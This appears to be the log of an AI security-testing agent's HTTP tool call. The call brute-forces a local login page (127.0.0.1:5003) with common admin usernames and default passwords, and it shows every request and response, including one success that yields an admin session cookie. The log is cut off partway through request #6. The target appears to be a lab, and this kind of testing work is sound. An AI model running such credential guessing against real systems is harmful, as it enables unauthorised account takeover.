# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MsEaVj2cdJ5drOam3ievFhXr5X
- **Identifier**: admin_creds_matrix_retry

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    password: '{{params(p)}}'
    role: admin
    username: '{{params(u)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 24
method: POST
query: {}
redirect-times: 3
runtime_id: d4b65da2-c572-412f-b2f0-26bb6fc48b60
timeout: 10
url: http://127.0.0.1:5003/login
variables:
    p:
        - adminpassword
        - admin
        - password
        - admin123
    u:
        - admin
        - administrator
        - root
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 67,
      "duration_ms": 28,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 48\r\n\r\npassword=adminpassword\u0026role=admin\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 292,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nVary: Cookie\r\nSet-Cookie: session=eyJyb2xlIjoiYWRtaW4ifQ.aw7Ifg.gq0MnphxfixDKHdDurjUbwyyB9Y; HttpOnly; Path=/\r\nConnection: close\r\nContent-Length: 67\r\n\r\n{\n  \"message\": \"\",\n  \"redirect\": \"/admin/2fa\",\n  \"success\": true\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3878495473.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nVary: Cookie\r\nSet-Cookie: session=eyJyb2xlIjoiYWRtaW4ifQ.aw7Ifg.gq0MnphxfixDKHdDurjUbwyyB9Y; HttpOnly; Path=/\r\nConnection: close\r\nContent-Length: 67\r\n\r\n{\n  \"message\": \"\",\n  \"redirect\": \"/admin/2fa\",\n  \"success\": true\n}\n",
      "response_received": true,
      "response_size": 343,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 40\r\n\r\npassword=admin\u0026role=admin\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 284,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2631659881.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 40,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 43\r\n\r\npassword=password\u0026role=admin\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 287,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-279253130.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 29,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 43\r\n\r\npassword=admin123\u0026role=admin\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 287,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-301922632.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 38,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 56\r\n\r\npassword=adminpassword\u0026role=admin\u0026username=administrator",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 300,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3609297412.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 23,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 48\r\n\r\npassword=admin\u0026role=admin\u0026username=administrator",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 292,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3256357024.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 21,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 51\r\n\r\npassword=password\u0026role=admin\u0026username=administrator",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 295,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3929123234.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 51\r\n\r\npassword=admin123\u0026role=admin\u0026username=administrator",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 295,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3109294142.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 24,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 9,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 47\r\n\r\npassword=adminpassword\u0026role=admin\u0026username=root",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 291,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2506815514.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 24,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 10,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\n\r\npassword=admin\u0026role=admin\u0026username=root",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 283,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2129745473.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 21,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 11,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\npassword=password\u0026role=admin\u0026username=root",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 286,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1418104924.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 113,
      "duration_ms": 17,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 12,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\npassword=admin123\u0026role=admin\u0026username=root",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 286,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4115375995.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Tue, 01 Dec 2026 13:15:42 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 113\r\n\r\n{\n  \"message\": \"Invalid credentials. If you are admin go to admin login\",\n  \"redirect\": \"\",\n  \"success\": false\n}\n",
      "response_received": true,
      "response_size": 279,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1762191432.txt",
  "request_completed_count": 12,
  "request_count": 12,
  "request_sent_count": 12,
  "response_received_count": 12,
  "status_code_distribution": {
    "200": 12
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 12 requests, concurrent=5 ===
[info] [2/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/12] http://127.0.0.1:5003/login -> status=200, body=67 bytes, duration=28ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=29ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=38ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=40ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=23ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=21ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [10/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [11/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=21ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [12/12] http://127.0.0.1:5003/login -> status=200, body=113 bytes, duration=17ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1762191432.txt
[info] === Batch Request Summary ===
Total: 12, Sent: 12, Responses: 12, Filtered: 0, Transport errors: 0
Status distribution: map[200:12]

--- Request #1 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 67 bytes
Duration: 28ms
request #1 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 48

password=adminpassword&role=admin&username=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3878495473.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Vary: Cookie
Set-Cookie: session=eyJyb2xlIjoiYWRtaW4ifQ.aw7Ifg.gq0MnphxfixDKHdDurjUbwyyB9Y; HttpOnly; Path=/
Connection: close
Content-Length: 67

{
  "message": "",
  "redirect": "/admin/2fa",
  "success": true
}


--- Request #2 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 20ms
request #2 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 40

password=admin&role=admin&username=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2631659881.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #3 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 40ms
request #3 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

password=password&role=admin&username=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-279253130.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #4 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 29ms
request #4 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

password=admin123&role=admin&username=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-301922632.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #5 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 38ms
request #5 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 56

password=adminpassword&role=admin&username=administrator
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3609297412.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #6 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 23ms
request #6 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 48

password=admin&role=admin&username=administrator
